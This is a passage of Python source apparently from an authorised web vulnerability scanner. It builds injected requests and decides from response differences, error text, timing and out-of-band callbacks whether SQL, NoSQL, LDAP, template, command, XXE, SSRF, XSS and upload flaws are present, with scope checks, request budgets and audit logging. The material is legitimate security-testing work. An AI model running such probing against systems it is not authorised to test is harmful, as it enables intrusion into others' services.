                            f'Content-Disposition: form-data; name="{k}"'
                            f"\r\n\r\n{v}\r\n")
            chunks.append(
                f"--{boundary}\r\n"
                f'Content-Disposition: form-data; '
                f'name="{param or "file"}"; filename="{filename}"\r\n'
                f"Content-Type: {content_type or 'application/octet-stream'}"
                f"\r\n\r\n{value}\r\n")
            chunks.append(f"--{boundary}--\r\n")
            headers = {"Content-Type":
                       f"multipart/form-data; boundary={boundary}"}
            return base_url, "".join(chunks), headers
        if loc in ("json", "xml", "form", "body", "urlencoded",
                   "header", "cookie", "path"):
            candidate = Candidate(name=param or "id", location=loc,
                                  endpoint=base_url, method=method)
            mat = self.materializer.materialize(candidate, value, base_url="")
            out_body = mat.get("body", "")
            if loc == "json" and param:
                # A payload that is itself a JSON object/array (NoSQL
                # operator injection) must be sent as a structured value,
                # not as an escaped JSON string.
                try:
                    structured = json.loads(value)
                except Exception:
                    structured = None
                if isinstance(structured, (dict, list)):
                    if body:
                        try:
                            parsed = json.loads(body)
                        except Exception:
                            parsed = None
                        if isinstance(parsed, dict):
                            parsed[param] = structured
                            out_body = json.dumps(parsed)
                    else:
                        out_body = json.dumps({param: structured})
                    mat.setdefault("headers", {})["Content-Type"] = \
                        "application/json"
                    return mat["url"], out_body, mat.get("headers", {})
            if body and loc in ("json", "xml", "form", "body", "urlencoded") \
                    and method not in ("GET", "HEAD") and param:
                # Preserve sibling fields from the discovered request
                # template (e.g. a login form's other inputs) instead of
                # sending the tested parameter alone.
                if loc == "json":
                    try:
                        parsed = json.loads(body)
                        if isinstance(parsed, dict):
                            parsed[param] = value
                            out_body = json.dumps(parsed)
                    except Exception:
                        pass
                elif loc != "xml":
                    pairs = [(k, value if k == param else v)
                             for k, v in parse_qsl(body, keep_blank_values=True)]
                    if not any(k == param for k, _v in pairs):
                        pairs.append((param, value))
                    out_body = urlencode(pairs)
            return mat["url"], out_body, mat.get("headers", {})
        headers = {}
        if method == "GET" or not body:
            parts = urlsplit(base_url)
            query = parse_qsl(parts.query, keep_blank_values=True)
            if param:
                query = [(k, v) for k, v in query if k != param]
                query.append((param, value))
            new_query = urlencode(query)
            url = urlunsplit((parts.scheme, parts.netloc, parts.path,
                              new_query, parts.fragment))
            return url, "", headers
        if param:
            pairs = parse_qsl(body, keep_blank_values=True)
            pairs = [(k, v) for k, v in pairs if k != param]
            pairs.append((param, value))
            new_body = urlencode(pairs)
        else:
            new_body = f"{body}{value}"
        headers["Content-Type"] = "application/x-www-form-urlencoded"
        return base_url, new_body, headers

    # ---- analysis ----------------------------------------------------------

    def _evaluate(self, vuln_class: str, baseline: dict, marker: str,
                  probe_id: str, probe: dict, payload_value=None,
                  filename=None) -> dict:
        baseline = self.normalizer.normalize(baseline)
        probe = self.normalizer.normalize(probe)
        diff = _diff(baseline, probe)
        body = _body(probe)
        marker_seen = _marker_in(body, marker) or _marker_in(
            _header(probe, "location"), marker)
        syntax_seen = False
        if vuln_class in SYNTAX_CLASSES:
            if payload_value is None:
                # Legacy direct callers that do not supply the payload keep
                # the old marker-only behaviour; scan()/validation pass it.
                syntax_seen = marker_seen
            else:
                syntax_seen = (
                    _syntax_seen(body, payload_value, marker)
                    or _syntax_seen(_header(probe, "location"),
                                    payload_value, marker))
        triggered = False
        reason = ""
        if vuln_class == "sqli":
            if probe_id == "sqli_quote" and SQL_ERROR_RE.search(body):
                triggered, reason = True, "sql_error_marker"
            elif (probe_id == "sqli_quote"
                  and diff["probe_status"] >= 500
                  and diff["baseline_status"] < 500):
                triggered, reason = True, "sql_error_status"
            elif probe_id == "sqli_union_error" and (
                    SQL_ERROR_RE.search(body)
                    or (diff["probe_status"] >= 500
                        and diff["baseline_status"] < 500)):
                triggered, reason = True, "sql_union_error"
            elif probe_id in BOOL_TRUE_IDS or probe_id in BOOL_FALSE_IDS:
                triggered = bool(diff["body_changed"] or
                                 diff["length_changed"] or
                                 diff["status_changed"] or
                                 diff["location_changed"])
                reason = "boolean_differential"
            elif probe_id in TIME_PROBE_IDS:
                base_ms = float((baseline or {}).get("elapsed_ms") or 0.0)
                probe_ms = float((probe or {}).get("elapsed_ms") or 0.0)
                reproducible = bool((probe or {}).get("reproducible", True))
                if (probe_ms - base_ms >= self._time_threshold() * 1000.0
                        and reproducible):
                    triggered, reason = True, "time_based_blind"
        elif probe_id in FILE_ORACLES:
            oracle, file_reason = FILE_ORACLES[probe_id]
            if oracle in body and oracle not in _body(baseline):
                triggered, reason = True, file_reason
        elif vuln_class == "command" and probe_id in TIME_PROBE_IDS:
            base_ms = float((baseline or {}).get("elapsed_ms") or 0.0)
            probe_ms = float((probe or {}).get("elapsed_ms") or 0.0)
            reproducible = bool((probe or {}).get("reproducible", True))
            if (probe_ms - base_ms >= self._time_threshold() * 1000.0
                    and reproducible):
                triggered, reason = True, "time_based_blind"
        elif probe_id == "xss_url":
            # The javascript: payload carries no escapable syntax, so a
            # verbatim reflection anywhere (even HTML-escaped text) would
            # match. It only fires when the payload lands as an href value.
            if payload_value and re.search(
                    r"(?i)href\s*=\s*['\"]?\s*"
                    + re.escape(str(payload_value)), body):
                triggered, reason = True, "href_javascript_reflected"
        elif vuln_class in SYNTAX_CLASSES:
            if syntax_seen and (diff["body_changed"] or
                                diff["length_changed"] or
                                diff["status_changed"]):
                triggered, reason = True, "payload_syntax_reflected"
        elif vuln_class == "ssti":
            err_oracle = SSTI_ERROR_ORACLES.get(probe_id)
            if err_oracle is not None:
                # Blind path: the engine raised instead of emitting output.
                # Error text (or a fresh 5xx) with the literal source
                # expression absent proves evaluation; an echoed payload
                # or a baseline that already errors proves nothing.
                expr, error_texts = err_oracle
                lowered = body.lower()
                base_lowered = _body(baseline).lower()
                error_seen = (
                    (diff["probe_status"] >= 500
                     and diff["baseline_status"] < 500)
                    or any(t in lowered for t in error_texts))
                if (error_seen and expr not in body
                        and not any(t in base_lowered for t in error_texts)
                        and diff["baseline_status"] < 500):
                    triggered, reason = True, "template_error_differential"
            else:
                # Fires only when the expected result appears AND the source
                # expression does not: a page merely containing "49" (prices,
                # ids) or echoing the literal payload is not template eval.
                ssti_oracle = SSTI_ORACLES.get(probe_id)
                if ssti_oracle is None and probe_id not in SSTI_ORACLES:
                    ssti_oracle = ("49", ("7*7", "7 * 7"))
                if ssti_oracle is not None and isinstance(ssti_oracle, tuple):
                    expected, exprs = ssti_oracle
                    if (expected in body and expected not in _body(baseline)
                            and not any(e in body for e in exprs)):
                        triggered, reason = True, "template_eval_marker"
        elif vuln_class == "ssrf" and probe_id in SSRF_ORACLES:
            markers = SSRF_ORACLES[probe_id]
            base_body = _body(baseline)
            if (any(m in body for m in markers)
                    and not any(m in base_body for m in markers)):
                triggered, reason = True, "cloud_metadata_disclosure"
        elif vuln_class == "ldap":
            if probe_id.startswith("ldap_bool"):
                # Blind pair: the wildcard twin widens the search (entries
                # returned, input not echoed); the nonexistent twin looks
                # like the empty baseline. Status must stay put.
                if (not diff["status_changed"] and not marker_seen
                        and (diff["body_changed"]
                             or diff["length_changed"])):
                    triggered, reason = True, "boolean_differential"
            elif marker_seen and (diff["body_changed"] or
                                  diff["length_changed"]):
                triggered, reason = True, "marker_reflected_differential"
        elif vuln_class == "nosql":
            if probe_id.startswith("nosql_") and (
                    diff["location_changed"]
                    or (diff["status_changed"]
                        and diff["probe_status"] < 400
                        and diff["baseline_status"] >= 400)):
                # Auth-style differential: operator payload turned a failed
                # login (4xx) into a success (2xx/redirect). A bare 5xx on
                # the probe is an error page, not a bypass.
                triggered, reason = True, "auth_bypass_differential"
            elif marker_seen and (diff["body_changed"] or
                                  diff["length_changed"]):
                triggered, reason = True, "marker_reflected_differential"
        elif vuln_class == "redirect":
            location = _header(probe, "location")
            if marker_seen and location:
                triggered, reason = True, "redirect_marker_in_location"
        elif vuln_class == "upload":
            segments = (filename or "").lower().split(".")[1:]
            lowered = body.lower()
            rejected = diff["probe_status"] >= 400 or any(
                t in lowered for t in ("not allowed", "invalid file",
                                       "file extension", "forbidden",
                                       "upload rejected", "rejected"))
            dangerous = bool(segments) and any(
                s in DANGEROUS_UPLOAD_EXTS for s in segments)
            if (dangerous and filename and filename.lower() in lowered
                    and not rejected):
                # Server stored (and reports) the file under a
                # web-executable name: extension validation bypassed.
                # A rejection page echoing the name is excluded above.
                triggered, reason = True, "dangerous_extension_stored"
            elif (marker_seen and not (dangerous and rejected)
                    and (diff["body_changed"] or diff["length_changed"])):
                triggered, reason = True, "upload_metadata_reflected"
        elif vuln_class == "xxe":
            # Marker reflection + diff. SSRF deliberately has no such
            # fallback: a reflected URL proves nothing about a fetch, so
            # ssrf probes fire only via the metadata oracle above or an
            # OOB callback appended by scan().
            if marker_seen and (diff["body_changed"] or
                                diff["length_changed"] or
                                diff["status_changed"]):
                triggered, reason = True, "marker_reflected_differential"
        return {"payload_id": probe_id, "triggered": triggered,
                "reason": reason, "marker_seen": marker_seen,
                "syntax_seen": syntax_seen, "diff": diff}

    def _masked_pair_body(self, probe: dict, payload_value: str,
                          marker: str) -> str:
        """Normalized probe body with the payload/marker echo masked out."""
        body = _body(self.normalizer.normalize(probe))
        raw = str(payload_value or "")
        tokens = {raw, unquote(raw), quote_plus(raw, safe=""),
                  quote_plus(unquote(raw), safe=""), marker}
        for token in sorted((t for t in tokens if t), key=len, reverse=True):
            body = body.replace(token, "<<PAYLOAD>>")
        return body

    def _pair_signature(self, probe: dict, payload_value: str,
                        marker: str) -> tuple:
        """Response signature for TRUE/FALSE pair comparison.

        Status and redirect-target *path* are part of the signature: login
        endpoints signal success by redirecting (or by erroring downstream)
        with empty bodies on both branches, which a body-only comparison
        would wrongly call identical. Query strings are excluded so
        per-request session tokens cannot manufacture a differential.
        """
        probe = probe or {}
        return (_status(probe),
                _location_path(_header(probe, "location")),
                self._masked_pair_body(probe, payload_value, marker))

    def _adjudicate_sqli_boolean_pair(self, results: list[dict],
                                      probes_by_id: dict,
                                      payloads_by_id: dict,
                                      marker: str) -> list[dict]:
        """Adjudicate each SQLi TRUE/FALSE pair against itself.

        Each probe alone differing from baseline is not evidence: an echoing
        parameter changes the body for both payloads. Only when the TRUE and
        FALSE response signatures (status, redirect path, masked body)
        differ from *each other* is there a boolean signal, attributed to
        the TRUE payload.
        """
        by_id = {r.get("payload_id"): r for r in results}
        for true_id, false_id in BOOL_PAIRS:
            true_r = by_id.get(true_id)
            false_r = by_id.get(false_id)
            if true_r is None or false_r is None:
                continue
            true_sig = self._pair_signature(
                probes_by_id.get(true_id) or {},
                payloads_by_id.get(true_id, ""), marker)
            false_sig = self._pair_signature(
                probes_by_id.get(false_id) or {},
                payloads_by_id.get(false_id, ""), marker)
            if true_sig == false_sig:
                for r in (true_r, false_r):
                    r["triggered"] = False
                    r["reason"] = "boolean_pair_identical"
            else:
                true_r["triggered"] = True
                true_r["reason"] = "boolean_differential"
                false_r["triggered"] = False
                false_r["reason"] = "boolean_pair_suppressed"
        return results

    def scan(self, vuln_class: str, location: str, *, param: str | None = None,
             method: str = "GET", body: str | None = None,
             context: str | None = None, baseline: dict | None = None,
             probes: dict | None = None, requester=None,
              asset_id: int | None = None, marker: str | None = None,
              input_location: str = "query",
              allowed_host: str | None = None) -> dict:
        vuln_class = (vuln_class or "").lower()
        if vuln_class not in SUPPORTED_CLASSES:
            raise ValueError(f"unsupported vuln class: {vuln_class}")
        if not location:
            raise ValueError("location is required")
        self._guard_url(location)
        level = str(self._conf("payload_level", "safe")).lower()
        if level not in PAYLOAD_LEVELS:
            level = "safe"
        maximum = int(self._conf("max_requests", 20))
        marker = marker or self._marker()
        ctx = context or detect_context(_body(baseline or {}), location)
        if ctx not in CONTEXTS:
            ctx = "unknown"
        allowed = None
        if vuln_class == "ssrf":
            allowed = _allowed_host(allowed_host) or _allowed_host(
                _param_value(param, body, input_location, location))
        payloads = self._payloads(vuln_class, ctx, level, marker,
                                  allowed_host=allowed)
        negative = self._negative_control(vuln_class, marker)
        # Sanitized request shape persisted with any candidate so validation
        # can replay the original method/param/input-location/body instead
        # of assuming a GET query request.
        shape = request_shape(param, method, input_location, body,
                              payload_level=level)
        requester = requester or self._default_requester
        if probes is None and baseline is None:
            if vuln_class == "sqli" and level == "balanced":
                baseline = self._timed_baseline(requester, method, location,
                                                body)
            else:
                baseline = requester(method, location, body or "", {})
        baseline = baseline or {}
        results: list[dict] = []
        probes_by_id: dict = {}
        payloads_by_id: dict = {}
        requests_sent = 0
        for payload in payloads:
            if requests_sent >= maximum:
                break
            if probes is not None:
                probe = probes.get(payload["id"])
                if probe is None:
                    continue
            else:
                url, new_body, headers = self._build_request(
                    location, param, method, body, str(payload["value"]),
                    input_location, filename=payload.get("filename"),
                    content_type=payload.get("content_type"))
                probe = requester(method, url, new_body, headers)
                requests_sent += 1
                if payload["id"] in TIME_PROBE_IDS and self._time_repeats() > 1:
                    probe = self._repeat_timing(
                        requester, method, location, param, body,
                        str(payload["value"]), input_location, probe)
            probes_by_id[payload["id"]] = probe
            payloads_by_id[payload["id"]] = str(payload["value"])
            results.append(self._evaluate(vuln_class, baseline, marker,
                                          payload["id"], probe,
                                          payload_value=str(payload["value"]),
                                          filename=payload.get("filename")))
            results[-1]["payload"] = payload
        if vuln_class == "sqli":
            results = self._adjudicate_sqli_boolean_pair(
                results, probes_by_id, payloads_by_id, marker)
        oob_hits: dict[str, bool] = {}
        if self._oob_host():
            for r in list(results):
                payload_id = str(r["payload"]["id"])
                suffix = OOB_TOKEN_SUFFIX.get(payload_id)
                if not suffix:
                    continue
                token = f"{marker}-{suffix}"
                hit = self._oob_hit(token)
                oob_hits[payload_id] = hit
                if hit:
                    results.append({
                        **r, "payload_id": payload_id + "_oob_callback",
                        "triggered": True, "reason": "oob_callback_received",
                        "oob_token": token})
        # negative control (never counts toward max_requests budget)
        neg_probe = None
        if probes is not None:
            neg_probe = probes.get("negative_control")
        else:
            url, new_body, headers = self._build_request(
                location, param, method, body, str(negative["value"]),
                input_location)
            neg_probe = requester(method, url, new_body, headers)
        # For syntax classes the negative control fires only if an *attack*
        # payload's syntax appears even though only the benign marker was
        # sent; benign marker reflection alone is expected when the parameter
        # echoes its value and must not downgrade a real syntax reflection.
        neg_payload_value: list[str] | str
        if vuln_class in SYNTAX_CLASSES:
            neg_payload_value = [str(p["value"]) for p in payloads]
        else:
            neg_payload_value = str(negative["value"])
        neg_result = self._evaluate(vuln_class, baseline, marker,
                                    "negative_control", neg_probe or {},
                                    payload_value=neg_payload_value)
        triggered = [r for r in results if r["triggered"]]
        candidate_id: int | None = None
        verdict = self.validation.classify(
            differential=bool(triggered),
            negative_triggered=neg_result["triggered"])
        confidence, status = verdict["confidence"], verdict["status"]
        rule = f"vuln.{vuln_class}.{status}"
        if triggered:
            candidate_id = self.db.record_vuln_candidate(
                self.program_id, vuln_class, location=location, rule=rule,
                confidence=confidence, status=status, asset_id=asset_id)
            evidence = {
                "vuln_class": vuln_class, "location": location,
                "input_location": input_location,
                "request": shape,
                "candidate_key": FindingCorrelation.candidate_key(
                    self.program_id, vuln_class, location, param, method),
                "context": ctx, "marker": marker, "payload_level": level,
                "oob": "enabled" if self._oob_callback() else "disabled",
                "oob_callbacks": oob_hits,
                "baseline": _safe_response(baseline),
                "negative_control": {"payload": negative,
                                     "result": neg_result},
                "probes": [{"payload": r["payload"], "result": {
                    "triggered": r["triggered"], "reason": r["reason"],
                    "marker_seen": r["marker_seen"],
                    "syntax_seen": r.get("syntax_seen", False),
                    "diff": r["diff"]}}
                    for r in results],
                "timestamp": _now(),
            }
            evidence_id = _sha(json.dumps(evidence, default=str,
                                          sort_keys=True))
            self.db.record_vuln_evidence(candidate_id, evidence_id)
            for r in results:
                self.db.record_vuln_payload(
                    candidate_id, str(r["payload"]["id"]), ctx,
                    {"triggered": r["triggered"], "reason": r["reason"],
                     "diff": r["diff"], "request": shape})
        self.db.add_history(self.program_id, "vuln_scanned", "cli",
                            {"class": vuln_class, "location": location,
                             "candidate_id": candidate_id,
                             "triggered": len(triggered)})
        self._audit().write("vuln_scanned", program_id=self.program_id,
                            vuln_class=vuln_class, location=location,
                            candidate_id=candidate_id,
                            triggered=len(triggered))
        return {"class": vuln_class, "location": location, "context": ctx,
                "payload_level": level, "candidate_id": candidate_id,
                "request": shape,
                "confidence": confidence, "status": status, "rule": rule,
                "triggered": len(triggered),
                "negative_control_triggered": neg_result["triggered"],
                "results": [{"payload_id": r["payload_id"],
                             "triggered": r["triggered"],
                             "reason": r["reason"],
                             "syntax_seen": r.get("syntax_seen", False)}
                            for r in results]}


    def audit(self, location: str, *, param: str | None = None,
              classes=INJECTION_CLASSES, **kwargs) -> dict:
        """Run the modular injection framework across classes for one parameter."""
        results = []
        for vuln_class in classes:
            results.append(self.scan(vuln_class, location, param=param, **kwargs))
        return {
            "location": location,
            "param": param,
            "classes": list(classes),
            "results": results,
            "candidates": [r for r in results if r.get("candidate_id")],
        }

    def _classes_for_candidate(self, candidate) -> list[str]:
        """Pick injection classes from parameter semantics, not uniformly.

        Auditing every class at every parameter is why pipelines burn their
        budget (and emit needs_manual noise) on irrelevant probes: a numeric
        id cannot be a string-XSS sink, a file parameter is a traversal
        target not an LDAP filter, and only auth-shaped inputs warrant
        NoSQL/LDAP operator probes. Explicit ``classes=`` on
        ``audit_discovered`` still overrides this selection.
        """
        name = str(getattr(candidate, "name", "") or "").lower()
        cat = str(getattr(candidate, "category", "") or "").lower()
        ep = str(getattr(candidate, "endpoint", "") or "").lower()
        loc = str(getattr(candidate, "location", "") or "query").lower()
        sample = str(getattr(candidate, "value_sample", "") or "").strip()
        numeric = bool(
            re.fullmatch(r"\d+", sample)
            or re.fullmatch(r"[0-9a-f]{8}-[0-9a-f]{4}-[0-9a-f]{4}-[0-9a-f]{4}"
                            r"-[0-9a-f]{12}", sample, re.IGNORECASE)
            or re.fullmatch(r"[\w-]*?(^id$|_id$|uuid|guid|_ref$|_sku$|_zip$|"
                            r"_count$|_limit$|_offset$|_page$|_num$|"
                            r"(user|object|account|customer|order|product|"
                            r"session)_?id$)", name)
            or cat == "object_id")
        authish = bool(
            cat in ("auth", "authz", "user_id", "sensitive")
            or re.search(r"(login|auth|signin|sign-in|passwd|password|"
                         r"username|user|email|mail|uid|token|session)",
                         f"{ep} {name}"))
        fileish = bool(
            cat in ("file_path", "upload")
            or re.search(r"(file|path|template|include|download|upload|doc|"
                         r"page|image|media|attachment|filename)", name))
        urlish = bool(
            cat == "redirect"
            or re.search(r"(^|_)(url|uri|next|return|redirect|callback|"
                         r"webhook|host|fetch|proxy|src|link|target)($|_)",
                         name))
        wanted: set[str] = {"sqli"}
        if not numeric:
            wanted.add("xss")
        if fileish:
            wanted.add("traversal")
        if urlish:
            wanted.update(["ssrf", "traversal"])
        if loc == "xml" or sample.startswith("<"):
            wanted.add("xxe")
        if authish or loc == "json":
            wanted.add("nosql")
        if cat in ("auth", "authz") or "ldap" in ep or "directory" in ep:
            if re.search(r"(user|uid|login|cn|ou|dn|filter|search|name)", name):
                wanted.add("ldap")
        if not numeric and (
                name in ("q", "s", "keyword", "term", "input", "value")
                or re.search(r"(query|search|title|content|message|template|"
                             r"preview|comment|subject|body|text|name)",
                             name)
                or "{{" in sample or "${" in sample):
            wanted.add("ssti")
        if re.search(r"(cmd|command|exec|shell|ping)", name) or (
                name in ("ip", "host", "hostname")
                and re.search(r"(diag|ping|test|trace|mtr)", ep)):
            wanted.add("command")
        order = ("sqli", "xss", "nosql", "traversal", "ssrf", "xxe", "ssti",
                 "ldap", "command")
        picked = [c for c in order if c in wanted]
        return picked or ["sqli", "xss"]

    def audit_discovered(self, classes=None, limit: int = 100,
                         **kwargs) -> dict:
        """Auto-discover injection points from existing intel and audit each.

        Candidates are deduplicated at path level (scheme/query variants of
        the same endpoint+method+parameter collapse to one) and ordered by
        intel risk (then by real form body template) before the ``limit``
        budget is applied, so a crawl that records the same parameter on
        dozens of URLs cannot starve genuinely risky parameters such as
        login-form fields out of the audit budget.
        """
        discovery = CandidateDiscovery(self.db, self.program_id)
        results = []
        skipped = 0
        # Relative endpoint paths (API inventories) resolve against the
        # first discovered target host for this program.
        base_host = ""
        try:
            targets = self.db.list_targets(self.program_id)
            if targets:
                base_host = str(targets[0].get("value") or "")
        except Exception:
            base_host = ""

        risk_rank = {"critical": 4, "high": 3, "medium": 2, "low": 1}
        pool: dict[tuple, tuple[int, Candidate]] = {}
        order = 0
        for candidate in discovery.iter_parameters(limit=max(5000, int(limit))):
            order += 1
            name = str(candidate.name or "")
            endpoint = str(candidate.endpoint or "")
            if not endpoint or not name or "://" in name:
                continue
            if not endpoint.startswith(("http://", "https://")):
                if not base_host:
                    skipped += 1
                    continue
                endpoint = "https://" + base_host.rstrip("/") + "/" \
                    + endpoint.lstrip("/")
            parts = urlsplit(endpoint)
            key = ((parts.hostname or "").lower(), parts.path or "/",
                   (candidate.method or "GET").upper(), name.lower(),
                   (candidate.location or "query").lower())
            rank = risk_rank.get(str(candidate.risk or "").lower(), 0)
            existing = pool.get(key)
            if existing is None:
                pool[key] = (order, candidate)
            else:
                prev_order, prev = existing
                prev_rank = risk_rank.get(str(prev.risk or "").lower(), 0)
                if (rank, bool(candidate.body_template)) > \
                        (prev_rank, bool(prev.body_template)):
                    pool[key] = (prev_order, candidate)
        ordered = sorted(
            pool.values(),
            key=lambda oc: (-risk_rank.get(str(oc[1].risk or "").lower(), 0),
                            not bool(oc[1].body_template), oc[0]))
        # Guard-filter before applying the budget: out-of-scope candidates
        # are counted as skipped but must not consume audit slots.
        selected: list[tuple[str, Candidate]] = []
        for _order, candidate in ordered:
            if len(selected) >= int(limit):
                break
            endpoint = str(candidate.endpoint or "")
            if not endpoint.startswith(("http://", "https://")):
                endpoint = "https://" + base_host.rstrip("/") + "/" \
                    + endpoint.lstrip("/")
            try:
                self._guard_url(endpoint)
            except ScopeError:
                skipped += 1
                continue
            selected.append((endpoint, candidate))
        for endpoint, candidate in selected:
            try:
                chosen = classes if classes is not None else \
                    self._classes_for_candidate(candidate)
                extra = dict(kwargs)
                extra.setdefault(
                    "allowed_host",
                    _allowed_host(candidate.value_sample)
                    or _allowed_host(_param_value(
                        candidate.name, candidate.body_template or None,
                        candidate.location, endpoint)))
                results.append(self.audit(
                    endpoint, param=candidate.name, classes=chosen,
                    method=candidate.method,
                    body=candidate.body_template or None,
                    input_location=candidate.location, **extra))
            except ScopeError:
                skipped += 1
                continue
        return {"discovered": len(results), "skipped": skipped,
                "results": results}


def _safe_response(response: dict) -> dict:
    response = response or {}
    body = _body(response)
    return {"status": _status(response),
            "headers": {str(k): str(v) for k, v in
                        (response.get("headers") or {}).items()},
            "body": body[:2000], "body_size": _size(response)}


def _is_private(host: str) -> bool:
    try:
        infos = socket.getaddrinfo(host, None)
    except OSError:
        return False
    for info in infos:
        addr = info[4][0]
        try:
            ip = ipaddress.ip_address(addr)
        except ValueError:
            continue
        if ip.is_private or ip.is_loopback or ip.is_link_local:
            return True
    return False